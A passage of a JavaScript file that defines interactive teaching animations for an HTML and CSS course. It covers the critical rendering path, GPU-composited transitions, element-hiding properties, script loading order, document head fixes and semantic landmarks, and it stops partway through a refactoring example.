/* ==========================================================================
   TechToday - HTML & CSS Course Interactive Animations
   89 deterministic step-by-step visualisations for Basic & Advanced Theory
   mechanisms and multi-approach Question walkthroughs.
   ========================================================================== */

window.COURSE_VIZ_PLUGINS = window.COURSE_VIZ_PLUGINS || [];

window.COURSE_VIZ_PLUGINS.push((api) => {
    const {
        VIZ,
        esc,
        cellsHTML,
        barsHTML,
        dataGridHTML,
        svgHTML,
        boxHTML,
        capHTML,
        bandHTML,
        arrowHTML,
        codeHTML,
        panesHTML,
        timelineHTML,
        scene,
        rowHTML,
        stackHTML,
    } = api;

    /* Helper: horizontal pipeline diagram of 3-6 boxes with arrows and optional sublabels */
    const pipelineSVG = (steps, states = {}, subs = {}, W = 820, H = 124) => {
        const n = steps.length;
        const gap = 24;
        const pad = 18;
        const bw = Math.floor((W - pad * 2 - gap * (n - 1)) / n);
        let body = "";
        steps.forEach((label, i) => {
            const x = pad + i * (bw + gap);
            body += boxHTML(x, 26, bw, 44, label, states[i] || "n-idle", subs[i] || "");
            if (i < n - 1) {
                const edgeState =
                    states[i] === "n-done" && states[i + 1]
                        ? "e-done"
                        : states[i] === "n-act"
                            ? "e-act"
                            : "e-idle";
                body += arrowHTML(x + bw + 3, 48, x + bw + gap - 3, 48, edgeState);
            }
        });
        return svgHTML(W, H, body);
    };

    /* Helper: CSS viewport / box-layout schematic rendered in crisp SVG */
    const layoutStageSVG = (W, H, outerLabel, boxes, captions = []) => {
        let s = bandHTML(12, 10, W - 24, H - 20, outerLabel);
        boxes.forEach((b) => {
            s += boxHTML(b.x, b.y, b.w, b.h, b.label, b.state || "n-idle", b.sub || "");
        });
        captions.forEach((c) => {
            s += capHTML(c.x, c.y, c.text, c.anchor || "middle");
        });
        return svgHTML(W, H, s);
    };

    /* Helper: builds a multi-step progressive trace widget (6-9 frames) from declarative step specs */
    const buildTraceFrames = (steps) =>
        steps.map((st) => ({
            stage: st.stage,
            note: st.note,
        }));

    /* ======================================================================
       UNIT 1 — BASIC: DOCUMENT ARCHITECTURE & SEMANTIC HTML (Topics 1–5)
       ====================================================================== */

    VIZ["t01-render-pipeline"] = {
        title: "Critical Rendering Path: DOM + CSSOM to Composited Pixels",
        legend: [["lg-act", "active stage"], ["lg-done", "cached / complete"], ["lg-out", "excluded / skipped"]],
        options: [
            { value: "initial", label: "Initial Page Render (6 Stages)" },
            { value: "compositor", label: "Fast Path: transform / opacity Update" },
        ],
        build(opt = "initial") {
            const stages = ["1. DOM", "2. CSSOM", "3. Render Tree", "4. Layout", "5. Paint", "6. Composite"];
            if (opt === "compositor") {
                return buildTraceFrames([
                    {
                        stage: pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-done", 4: "n-done", 5: "n-done" }, { 5: "GPU layer ready" }),
                        note: "Initial scene: first paint completed and <code>.drawer</code> is uploaded as a promoted GPU compositor texture.",
                    },
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, { 0: "n-done", 1: "n-act", 2: "n-done", 3: "n-idle", 4: "n-idle", 5: "n-idle" }, { 1: "1.8 ms recalc" }),
                            rowHTML("class toggle", [{ t: ".drawer.is-open { transform: translateX(0) }", c: "is-act" }])
                        ),
                        note: "Step 1: Toggling <code>.is-open</code> recalculates computed style for <code>transform</code> (<code>1.8 ms</code>).",
                    },
                    {
                        stage: pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-out", 4: "n-idle", 5: "n-idle" }, { 3: "0 ms SKIPPED" }),
                        note: "Step 2: Because <code>transform</code> never alters box width, height, or flow offsets, <b>Layout</b> is completely skipped (<code>0 ms</code>)!",
                    },
                    {
                        stage: pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-out", 4: "n-out", 5: "n-idle" }, { 3: "0 ms SKIPPED", 4: "0 ms SKIPPED" }),
                        note: "Step 3: Because glyphs, colors, and borders inside the drawer did not change, <b>Paint</b> is also skipped (<code>0 ms</code>)!",
                    },
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-out", 4: "n-out", 5: "n-act" }, { 3: "skipped", 4: "skipped", 5: "0.9 ms GPU" }),
                            layoutStageSVG(760, 100, "GPU Compositor Thread Slides Layer Directly", [
                                { x: 40, y: 34, w: 200, h: 46, label: ".drawer (translateX: 0)", state: "n-act" },
                                { x: 260, y: 34, w: 460, h: 46, label: "<main> (0 pixels repainted)", state: "n-done" },
                            ])
                        ),
                        note: "Step 4: The GPU compositor shifts the existing layer matrix in <code>0.9 ms</code> (total <code>2.7 ms &lt;&lt; 8.33 ms</code> 120 Hz budget).",
                    },
                    {
                        stage: pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-out", 4: "n-out", 5: "n-done" }, { 3: "skipped", 4: "skipped", 5: "locked 120 fps" }),
                        note: "<b>Conclusion.</b> Animating <code>transform</code> and <code>opacity</code> bypasses main-thread Layout and Paint, staying smooth even while JS is busy.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        pipelineSVG(stages, { 0: "n-act" }, { 0: "UTF-8 -> Nodes" }),
                        panesHTML([
                            { title: "DOM Tree", items: [{ text: "h1.banner", cls: "is-act" }, { text: "p.secret (display:none)", cls: "is-act" }, { text: "span.ghost (visibility:hidden)", cls: "is-act" }] },
                            { title: "Render Tree", items: [], empty: "waiting on CSSOM..." },
                        ])
                    ),
                    note: "Stage 1: Streaming HTML bytes tokenize into tags and construct all three child nodes inside the <code>DOM</code>.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, { 0: "n-done", 1: "n-act" }, { 1: "render-blocking" }),
                        panesHTML([
                            { title: "CSSOM Rules", items: [{ text: ".banner { padding: 16px }", cls: "is-act" }, { text: ".secret { display: none }", cls: "is-act" }, { text: ".ghost { visibility: hidden }", cls: "is-act" }] },
                            { title: "Render Tree", items: [], empty: "blocked until CSSOM ready" },
                        ])
                    ),
                    note: "Stage 2: External CSS builds the <code>CSSOM</code>. The browser blocks rendering until CSSOM completes so raw unstyled HTML never flashes.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-act" }, { 2: "drops display:none" }),
                        panesHTML([
                            { title: "DOM Nodes", items: [{ text: "h1.banner", cls: "is-done" }, { text: "p.secret (display:none)", cls: "is-out" }, { text: "span.ghost (visibility:hidden)", cls: "is-cmp" }] },
                            { title: "Render Tree", items: [{ text: "Box(h1.banner)", cls: "is-done" }, { text: "Box(span.ghost) [reserves space]", cls: "is-cmp" }] },
                        ])
                    ),
                    note: "Stage 3: <code>Render Tree</code> excludes <code>display: none</code> nodes (<code>p.secret</code>), while keeping <code>visibility: hidden</code> boxes.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-act" }, { 3: "solves x,y,w,h" }),
                        layoutStageSVG(760, 116, "Viewport Geometry Pass (760px Wide)", [
                            { x: 34, y: 34, w: 692, h: 36, label: "h1.banner (0, 0, 760x56)", state: "n-act" },
                            { x: 34, y: 76, w: 190, h: 26, label: "span.ghost (0, 56, 96x24)", state: "n-cmp" },
                        ])
                    ),
                    note: "Stage 4: <code>Layout</code> computes exact <code>(x, y, width, height)</code> pixel boxes starting from the viewport root.",
                },
                {
                    stage: pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-done", 4: "n-act" }, { 4: "display list -> tiles" }),
                    note: "Stage 5: <code>Paint</code> records backgrounds, borders, shadows, and glyphs in stacking order and rasterizes bitmap tiles.",
                },
                {
                    stage: pipelineSVG(stages, { 0: "n-done", 1: "n-done", 2: "n-done", 3: "n-done", 4: "n-done", 5: "n-done" }, { 5: "60-120 Hz GPU" }),
                    note: "<b>Conclusion.</b> HTML builds DOM, CSS blocks render to build CSSOM, Render Tree prunes <code>display: none</code>, and Layout → Paint → Composite draws pixels.",
                },
            ]);
        },
    };

    VIZ["q01-drawer-pipeline"] = {
        title: "Off-Canvas Drawer Transition: left vs transform: translateX()",
        legend: [["lg-act", "active stage"], ["lg-out", "expensive reflow/repaint"], ["lg-done", "skipped / 120fps"]],
        options: [
            { value: "transform", label: "Optimal: transform: translateX() (Compositor)" },
            { value: "left", label: "Baseline: left: -280px -> 0 (Main-Thread Jank)" },
        ],
        build(opt = "transform") {
            const stages = ["Style", "Layout", "Paint", "Composite"];
            const offsets = [-280, -180, -80, 0];
            const frames = offsets.map((x, idx) => {
                if (opt === "left") {
                    return {
                        stage: stackHTML(
                            pipelineSVG(stages, { 0: "n-act", 1: "n-out", 2: "n-out", 3: "n-act" }, { 0: "1.8ms", 1: "4.6ms REFLOW", 2: "3.4ms PAINT", 3: "0.9ms" }),
                            layoutStageSVG(760, 110, `Step ${idx + 1}: left: ${x}px -> 10.7 ms (> 8.33 ms 120Hz budget!)`, [
                                { x: Math.max(22, 132 + Math.round(x * 0.38)), y: 36, w: 180, h: 52, label: `Drawer (left: ${x}px)`, state: "n-out" },
                                { x: 340, y: 36, w: 380, h: 52, label: "Document Layout Re-Validated", state: "n-cmp" },
                            ])
                        ),
                        note: `Frame ${idx + 1}: Mutating physical <code>left: ${x}px</code> dirties geometry, forcing synchronous Layout + Paint (<code>10.7 ms</code>).`,
                    };
                }
                const pct = Math.round((x / 280) * 100);
                return {
                    stage: stackHTML(
                        pipelineSVG(stages, { 0: "n-act", 1: "n-done", 2: "n-done", 3: "n-act" }, { 0: "1.8ms", 1: "0ms SKIPPED", 2: "0ms SKIPPED", 3: "0.9ms GPU" }),
                        layoutStageSVG(760, 110, `Step ${idx + 1}: translateX(${pct}%) -> 2.7 ms (<= 8.33 ms 120Hz budget!)`, [
                            { x: Math.max(22, 132 + Math.round(x * 0.38)), y: 36, w: 180, h: 52, label: `GPU Layer (${pct}%)`, state: idx === 3 ? "n-done" : "n-act" },
                            { x: 340, y: 36, w: 380, h: 52, label: "Main View (0 reflows, 0 repaints)", state: "n-idle" },
                        ])
                    ),
                    note: `Frame ${idx + 1}: <code>transform: translateX(${pct}%)</code> slides the existing GPU bitmap without touching Layout or Paint.`,
                };
            });
            frames.push({
                stage: rowHTML("Frame Budget Verdict", [
                    {
                        t: opt === "left" ? "left: 10.7ms/frame -> drops frames on 120Hz mobile" : "transform: 2.7ms/frame -> 4x faster, locked 120fps",
                        c: opt === "left" ? "is-out" : "is-done",
                    },
                ]),
                note: "<b>Conclusion.</b> Anchor fixed drawers once at <code>inset: 0 auto 0 0</code> and animate <code>transform: translateX(-100% -> 0)</code> on the GPU compositor.",
            });
            return frames;
        },
    };

    VIZ["q01-hiding-modes"] = {
        title: "Tree Participation: display: none vs visibility: hidden vs opacity: 0",
        legend: [["lg-done", "safe / intended"], ["lg-out", "ghost focus/click bug"], ["lg-cmp", "reserves box only"]],
        options: [
            { value: "optimal", label: "Optimal: Match Property to Tree Contract" },
            { value: "opacity-bug", label: "Baseline Bug: Bare opacity: 0 on Hidden Action" },
        ],
        build(opt = "optimal") {
            if (opt === "opacity-bug") {
                return buildTraceFrames([
                    {
                        stage: dataGridHTML(
                            [
                                ["Control", "CSS Rule", "Render Box", "Tab Focus", "Pointer Click"],
                                ["Delete Tenant", "opacity: 0", "YES (takes width)", "YES!", "YES!"],
                                ["Save Changes", "visible", "YES", "YES", "YES"],
                            ],
                            { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head", "0,4": "is-head", "1,3": "is-act", "1,4": "is-act" }
                        ),
                        note: "Initial scene: Developer hides admin-only <code>[Delete Tenant]</code> with <code>opacity: 0</code> alone.",
                    },
                    {
                        stage: rowHTML("Keyboard Tab #1", [{ t: "Focus lands on INVISIBLE [Delete Tenant]!", c: "is-out" }, { t: "[Save Changes]", c: "" }]),
                        note: "Step 1: Sighted keyboard user presses <code>Tab</code> — focus disappears onto the transparent destructive button!",
                    },
                    {
                        stage: rowHTML("Screen Reader", [{ t: "VoiceOver announces: 'Delete Tenant, button' to non-admin!", c: "is-out" }]),
                        note: "Step 2: Because <code>opacity: 0</code> stays in the Accessibility Tree, assistive tech still reads the hidden control aloud.",
                    },
                    {
                        stage: rowHTML("Mouse Hit-Test", [{ t: "Click at (24, 18) triggers Delete Tenant handler!", c: "is-out" }]),
                        note: "Step 3: Accidental clicks in the blank left toolbar gap fire the destructive action.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Use [hidden] / display:none, visibility:hidden, or opacity + visibility + inert", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Bare <code>opacity: 0</code> only hides painted pixels; pair it with <code>visibility: hidden</code> or <code>inert</code> to disable focus and clicks.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: dataGridHTML(
                        [
                            ["Property", "Render Box", "A11y Tree", "Tab / Clicks", "Fade Transition?"],
                            ["display: none / [hidden]", "NO (0 px)", "NO", "NO", "With allow-discrete"],
                            ["visibility: hidden", "YES (keeps slot)", "NO", "NO", "Flips after fade"],
                            ["opacity:0 + visibility:hidden", "YES", "NO", "NO", "YES (150ms fade)"],
                        ],
                        { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head", "0,4": "is-head", "1,1": "is-done", "2,1": "is-cmp", "3,4": "is-done" }
                    ),
                    note: "Initial overview: each hiding property removes a distinct set of browser capabilities.",
                },
                {
                    stage: rowHTML("1. Admin Action", [{ t: "<button hidden> -> display: none (0px box, skipped by Tab & VoiceOver)", c: "is-done" }]),
                    note: "Case 1: <code>hidden</code> / <code>display: none</code> strips the node from Render Tree, Layout, Tab order, and Accessibility Tree.",
                },
                {
                    stage: rowHTML("2. Status Badge Slot", [{ t: ".status-slot.is-muted { visibility: hidden } (96px box held -> 0.00 CLS!)", c: "is-cmp" }]),
                    note: "Case 2: <code>visibility: hidden</code> preserves the <code>96px</code> box so sibling toolbar buttons never shift horizontally.",
                },
                {
                    stage: rowHTML("3. Fading Tooltip", [{ t: "Closed: opacity: 0; visibility: hidden; pointer-events: none", c: "is-act" }]),
                    note: "Case 3: Combining <code>opacity</code> + <code>visibility</code> transitions smoothly on open/close while blocking ghost interactions when closed.",
                },
                {
                    stage: rowHTML("All 3 Verified", [{ t: "0 ghost Tab stops", c: "is-done" }, { t: "0.00 CLS", c: "is-done" }, { t: "120fps tooltip fade", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Match <code>display: none</code> to full removal, <code>visibility: hidden</code> to layout reservation, and <code>opacity + visibility</code> to fades.",
                },
            ]);
        },
    };

    VIZ["t02-script-loading"] = {
        title: "HTML Parser Timeline: Plain <script> vs async vs defer",
        legend: [["lg-done", "HTML parsing"], ["lg-act", "JS fetch / execute"], ["lg-out", "parser blocked / race"]],
        options: [
            { value: "defer", label: "<script defer> (Parallel + Ordered Post-DOM)" },
            { value: "blocking", label: "Plain <script> (Parser-Blocking Stall)" },
            { value: "async", label: "<script async> (Network-Race Interrupt)" },
        ],
        build(opt = "defer") {
            const ticks = [{ at: 0, label: "0ms" }, { at: 0.35, label: "40ms" }, { at: 0.7, label: "90ms" }, { at: 1, label: "130ms" }];
            if (opt === "blocking") {
                return buildTraceFrames([
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.25, label: "Parse <head>", state: "n-done" }] },
                            { label: "app.js", marks: [] },
                        ], ticks, 0.25),
                        note: "t = 25ms: Parser reaches synchronous <code>&lt;script src=\"app.js\"&gt;</code> inside <code>&lt;head&gt;</code>.",
                    },
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.25, label: "Parse <head>", state: "n-done" }, { at: 0.25, width: 0.3, label: "BLOCKED ON NETWORK!", state: "n-out" }] },
                            { label: "app.js", marks: [{ at: 0.25, width: 0.3, label: "Fetch app.js", state: "n-act" }] },
                        ], ticks, 0.55),
                        note: "t = 25..70ms: HTML parsing freezes completely while waiting on the network round trip for <code>app.js</code>.",
                    },
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.25, label: "Parse <head>", state: "n-done" }, { at: 0.25, width: 0.45, label: "STILL PAUSED!", state: "n-out" }] },
                            { label: "app.js", marks: [{ at: 0.25, width: 0.3, label: "Fetch", state: "n-done" }, { at: 0.55, width: 0.15, label: "Exec (#app = null!)", state: "n-out" }] },
                        ], ticks, 0.7),
                        note: "t = 70..90ms: <code>app.js</code> runs before <code>&lt;body&gt;</code> is parsed — <code>document.querySelector(\"#app\")</code> returns <code>null</code>!",
                    },
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.25, label: "<head>", state: "n-done" }, { at: 0.25, width: 0.45, label: "Stall", state: "n-out" }, { at: 0.7, width: 0.3, label: "Parse <body> late", state: "n-done" }] },
                            { label: "app.js", marks: [{ at: 0.25, width: 0.3, label: "Fetch", state: "n-done" }, { at: 0.55, width: 0.15, label: "Crashed", state: "n-out" }] },
                        ], ticks, 1.0),
                        note: "<b>Conclusion.</b> Plain <code>&lt;script&gt;</code> in <code>&lt;head&gt;</code> stalls First Contentful Paint and executes before body DOM nodes exist.",
                    },
                ]);
            }
            if (opt === "async") {
                return buildTraceFrames([
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.35, label: "Streaming HTML", state: "n-done" }] },
                            { label: "vendor.js (async)", marks: [{ at: 0.08, width: 0.27, label: "Fetching (90ms total)...", state: "n-cmp" }] },
                            { label: "app.js (async)", marks: [{ at: 0.08, width: 0.27, label: "Fast 25ms fetch done!", state: "n-act" }] },
                        ], ticks, 0.35),
                        note: "t = 35ms: Both <code>async</code> scripts download in parallel, and smaller <code>app.js</code> finishes downloading BEFORE <code>vendor.js</code>!",
                    },
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.35, label: "HTML", state: "n-done" }, { at: 0.35, width: 0.12, label: "PAUSE", state: "n-out" }] },
                            { label: "vendor.js (async)", marks: [{ at: 0.08, width: 0.39, label: "Still downloading...", state: "n-cmp" }] },
                            { label: "app.js (async)", marks: [{ at: 0.08, width: 0.27, label: "Fetched", state: "n-done" }, { at: 0.35, width: 0.12, label: "Runs 1st!", state: "n-out" }] },
                        ], ticks, 0.47),
                        note: "t = 35..50ms: <code>app.js</code> interrupts HTML parsing and executes immediately — crashing if it calls <code>vendor.js</code>!",
                    },
                    {
                        stage: timelineHTML(760, [
                            { label: "HTML Parser", marks: [{ at: 0, width: 0.35, label: "HTML", state: "n-done" }, { at: 0.35, width: 0.12, label: "Pause", state: "n-out" }, { at: 0.47, width: 0.23, label: "HTML", state: "n-done" }, { at: 0.7, width: 0.12, label: "Pause", state: "n-out" }] },
                            { label: "vendor.js (async)", marks: [{ at: 0.08, width: 0.62, label: "Fetched", state: "n-done" }, { at: 0.7, width: 0.12, label: "Runs 2nd!", state: "n-cmp" }] },
                            { label: "app.js (async)", marks: [{ at: 0.08, width: 0.27, label: "Fetched", state: "n-done" }, { at: 0.35, width: 0.12, label: "Ran out-of-order", state: "n-out" }] },
                        ], ticks, 0.82),
                        note: "t = 90ms: <code>vendor.js</code> arrives later and executes second (network-race order, not document order!).",
                    },
                    {
                        stage: rowHTML("best fit", [{ t: "Use <script async> ONLY for standalone analytics / telemetry with 0 dependencies", c: "is-done" }]),
                        note: "<b>Conclusion.</b> <code>async</code> optimizes independent scripts that neither depend on full DOM readiness nor on sibling script ordering.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: timelineHTML(760, [
                        { label: "HTML Parser", marks: [{ at: 0, width: 0.35, label: "Uninterrupted HTML Parse...", state: "n-act" }] },
                        { label: "vendor.js (defer)", marks: [{ at: 0.05, width: 0.3, label: "Fetching (90ms)...", state: "n-act" }] },
                        { label: "app.js (defer)", marks: [{ at: 0.05, width: 0.24, label: "Fetched in 25ms (waits!)", state: "n-cmp" }] },
                    ], ticks, 0.35),
                    note: "t = 35ms: Both <code>defer</code> scripts fetch in parallel while HTML parses at full speed. <code>app.js</code> finishes early and waits patiently.",
                },
                {
                    stage: timelineHTML(760, [
                        { label: "HTML Parser", marks: [{ at: 0, width: 0.68, label: "Full DOM Tree Complete!", state: "n-done" }] },
                        { label: "vendor.js (defer)", marks: [{ at: 0.05, width: 0.58, label: "Fetched", state: "n-done" }] },
                        { label: "app.js (defer)", marks: [{ at: 0.05, width: 0.24, label: "Fetched (queued #2)", state: "n-done" }] },
                    ], ticks, 0.68),
                    note: "t = 88ms: HTML parsing finishes with zero parser stalls — every element in <code>&lt;body&gt;</code> now exists in the DOM.",
                },
                {
                    stage: timelineHTML(760, [
                        { label: "HTML Parser", marks: [{ at: 0, width: 0.68, label: "Full DOM Complete", state: "n-done" }] },
                        { label: "vendor.js (defer)", marks: [{ at: 0.68, width: 0.14, label: "1. Runs 1st", state: "n-act" }] },
                        { label: "app.js (defer)", marks: [{ at: 0.82, width: 0.14, label: "2. Runs 2nd", state: "n-cmp" }] },
                    ], ticks, 0.84),
                    note: "t = 88..120ms: Deferred scripts execute in strict document order: <code>vendor.js</code> first, then <code>app.js</code>.",
                },
                {
                    stage: timelineHTML(760, [
                        { label: "HTML Parser", marks: [{ at: 0, width: 0.68, label: "Full DOM Complete", state: "n-done" }, { at: 0.96, label: "DCL", state: "n-done" }] },
                        { label: "vendor.js (defer)", marks: [{ at: 0.68, width: 0.14, label: "Done", state: "n-done" }] },
                        { label: "app.js (defer)", marks: [{ at: 0.82, width: 0.14, label: "Done", state: "n-done" }] },
                    ], ticks, 0.96),
                    note: "<b>Conclusion.</b> <code>&lt;script defer&gt;</code> and <code>&lt;script type=\"module\"&gt;</code> combine parallel downloads, full DOM availability, and preserved order right before <code>DOMContentLoaded</code>.",
                },
            ]);
        },
    };

    VIZ["q02-head-audit"] = {
        title: "Document <head> Audit: Fixing 4 Production Startup Defects",
        legend: [["lg-out", "defect active"], ["lg-done", "verified clean"], ["lg-act", "applying fix"]],
        options: [
            { value: "fixed", label: "Optimal: Standards Mode + crossorigin + module" },
            { value: "broken", label: "Baseline: 4-Defect Legacy <head>" },
        ],
        build(opt = "fixed") {
            if (opt === "broken") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Defect 1: Missing Doctype", [{ t: "document.compatMode === 'BackCompat' (1999 Quirks Mode!)", c: "is-out" }]),
                        note: "Omitting <code>&lt;!DOCTYPE html&gt;</code> activates legacy Quirks Mode, altering table font inheritance and inline box heights.",
                    },
                    {
                        stage: rowHTML("Defect 2: Locked Viewport", [{ t: "user-scalable=no -> fails WCAG 1.4.4 200% zoom for low-vision users!", c: "is-out" }]),
                        note: "Disabling pinch-to-zoom blocks visually impaired mobile users from enlarging small text.",
                    },
                    {
                        stage: rowHTML("Defect 3: Double Font Fetch", [{ t: "1. preload (no-cors) DISCARDED", c: "is-out" }, { t: "2. @font-face (anonymous CORS) RE-DOWNLOADED!", c: "is-out" }]),
                        note: "Omitting <code>crossorigin</code> on <code>&lt;link rel=\"preload\" as=\"font\"&gt;</code> mismatches CORS mode and downloads the WOFF2 twice!",
                    },
                    {
                        stage: rowHTML("Defect 4: Blocking <script>", [{ t: "Runs before <body> -> querySelector('#app') === null!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Four tiny omissions in <code>&lt;head&gt;</code> trigger Quirks Mode, WCAG failure, wasted font bytes, and a null DOM crash.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Fix 1: Doctype + Lang + UTF-8", [{ t: "<!DOCTYPE html> -> CSS1Compat", c: "is-done" }, { t: "<html lang='en'> + <meta charset='UTF-8'>", c: "is-done" }]),
                    note: "Step 1: Lock Standards Mode on line 1, set <code>lang=\"en\"</code> for screen readers, and declare UTF-8 within the first 1024 bytes.",
                },
                {
                    stage: rowHTML("Fix 2: Accessible Viewport", [{ t: "<meta name='viewport' content='width=device-width, initial-scale=1'>", c: "is-done" }]),
                    note: "Step 2: Match mobile device CSS pixels while preserving full user pinch-to-zoom accessibility.",
                },
                {
                    stage: rowHTML("Fix 3: Single Font Preload", [{ t: "<link rel='preload' href='/fonts/geist.woff2' as='font' type='font/woff2' crossorigin>", c: "is-done" }]),
                    note: "Step 3: Including <code>crossorigin</code> matches <code>@font-face</code>'s anonymous CORS credential mode — <code>1</code> single WOFF2 download!",
                },
                {
                    stage: rowHTML("Fix 4: Non-Blocking Module", [{ t: "<script type='module' src='/app.js'> -> executes after #app exists", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Standards doctype, zoom-safe viewport, <code>crossorigin</code> font preload, and <code>type=\"module\"</code> form a rock-solid document skeleton.",
                },
            ]);
        },
    };

    VIZ["t03-landmarks-tree"] = {
        title: "DOM Landmarks & Sequential Heading Outline in the Accessibility Rotor",
        legend: [["lg-done", "exposed landmark"], ["lg-act", "rotor jump target"], ["lg-idle", "pending scan"]],
        build() {
            const W = 820, H = 240;
            const nodes = {
                body: { x: 330, y: 12, w: 160, h: 36, label: "<body>" },
                hdr: { x: 24, y: 88, w: 170, h: 42, label: "<header>", sub: "role: banner" },
                main: { x: 226, y: 88, w: 180, h: 42, label: "<main>", sub: "role: main (1 visible)" },
                aside: { x: 438, y: 88, w: 170, h: 42, label: "<aside>", sub: "complementary" },
                ftr: { x: 636, y: 88, w: 160, h: 42, label: "<footer>", sub: "contentinfo" },
                nav: { x: 24, y: 174, w: 170, h: 40, label: "<nav Primary>", sub: "navigation" },
                art: { x: 226, y: 174, w: 180, h: 40, label: "<article> h1->h2", sub: "article" },
            };
            const edges = [
                { a: "body", b: "hdr" }, { a: "body", b: "main" }, { a: "body", b: "aside" }, { a: "body", b: "ftr" },
                { a: "hdr", b: "nav" }, { a: "main", b: "art" },
            ];
            return buildTraceFrames([
                {
                    stage: scene(W, H, nodes, edges, { n: { body: "n-act" } }),
                    note: "Initial scene: Screen readers walk the DOM to populate the user's quick-jump <b>Landmark &amp; Heading Rotor</b>.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { body: "n-done", hdr: "n-act", nav: "n-act" }, e: { "body>hdr": "e-act", "hdr>nav": "e-act" } }),
                    note: "Step 1: Top-level <code>&lt;header&gt;</code> becomes <code>banner</code>; <code>&lt;nav aria-label=\"Primary\"&gt;</code> becomes a uniquely named <code>navigation</code> landmark.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { body: "n-done", hdr: "n-done", nav: "n-done", main: "n-act", art: "n-act" }, e: { "body>main": "e-act", "main>art": "e-act" } }),
                    note: "Step 2: Pressing the <code>main</code> shortcut skips header chrome straight to <code>&lt;main&gt;</code> and its standalone <code>&lt;article&gt;</code>.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { body: "n-done", hdr: "n-done", nav: "n-done", main: "n-done", art: "n-done", aside: "n-act", ftr: "n-act" }, e: { "body>aside": "e-act", "body>ftr": "e-act" } }),
                    note: "Step 3: <code>&lt;aside&gt;</code> exposes <code>complementary</code> (TOC/callouts) and top-level <code>&lt;footer&gt;</code> exposes <code>contentinfo</code>.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { body: "n-done", hdr: "n-done", nav: "n-done", main: "n-done", art: "n-done", aside: "n-done", ftr: "n-done" } }),
                    note: "<b>Conclusion.</b> Native semantic elements give keyboard, reader-mode, and screen-reader users instant structural navigation with zero JavaScript.",
                },
            ]);
        },
    };

    VIZ["q03-div-soup-refactor"] = {
        title: "Screen Reader Rotor: Div-Soup + h1->h4 Skip vs Semantic Landmarks",
        legend: [["lg-out", "0 landmarks / rank skip"], ["lg-done", "clean landmark & outline"], ["lg-act", "refactoring"]],
        options: [
            { value: "semantic", label: "Optimal: Landmarks + CSS Eyebrow + h1->h2" },
            { value: "divsoup", label: "Baseline: Div-Soup + <h4> Used for Small Font" },
        ],
        build(opt = "semantic") {
            if (opt === "divsoup") {
                return buildTraceFrames([
                    {
                        stage: panesHTML([
                            { title: "Author Div-Soup", items: [{ text: "<div class='top-bar'>", cls: "is-out" }, { text: "<div class='main'>", cls: "is-out" }, { text: "<div class='sidebar'>", cls: "is-out" }] },
                            { title: "VoiceOver Landmarks Rotor", items: [], empty: "0 landmarks exposed!" },
                        ]),
                        note: "Step 1: Sighted users see styled boxes, while VoiceOver's Landmarks Rotor opens completely empty (<code>role=\"generic\"</code> everywhere).",
                    },
                    {
                        stage: rowHTML("Eyebrow Abuse", [{ t: "<h4>ARCHITECTURE GUIDE</h4> placed ABOVE <h1>Event-Driven Billing</h1>!", c: "is-out" }]),
                        note: "Step 2: Using <code>&lt;h4&gt;</code> because its default font looks small opens the document outline at Level 4 before Level 1!",
                    },
                    {
                        stage: rowHTML("Section Skip", [{ t: "<h1>Event-Driven Billing</h1> -> <h4>1. Idempotency Keys</h4> (skips h2 & h3!)", c: "is-out" }]),
                        note: "Step 3: Jumping <code>h1 → h4</code> makes screen-reader users suspect two parent sections were hidden or failed to load.",
                    },
                    {
                        stage: rowHTML("audit", [{ t: "0 landmarks + 2 heading-hierarchy violations flagged in axe-core", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Never pick HTML tags for visual font size — tags declare document structure, CSS controls visual presentation.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Step 1: Outer Landmarks", [{ t: "<header> + <nav aria-label='Primary'> + <main> + <aside> + <footer>", c: "is-act" }]),
                    note: "Step 1: Replace structural wrapper <code>&lt;div&gt;</code>s with native HTML5 landmark tags and distinct <code>aria-label</code> names on multiple <code>&lt;nav&gt;</code> blocks.",
                },
                {
                    stage: rowHTML("Step 2: Decouple Eyebrow", [{ t: "<p class='eyebrow'>Architecture Guide</p> (0.75rem uppercase in CSS)", c: "is-done" }]),
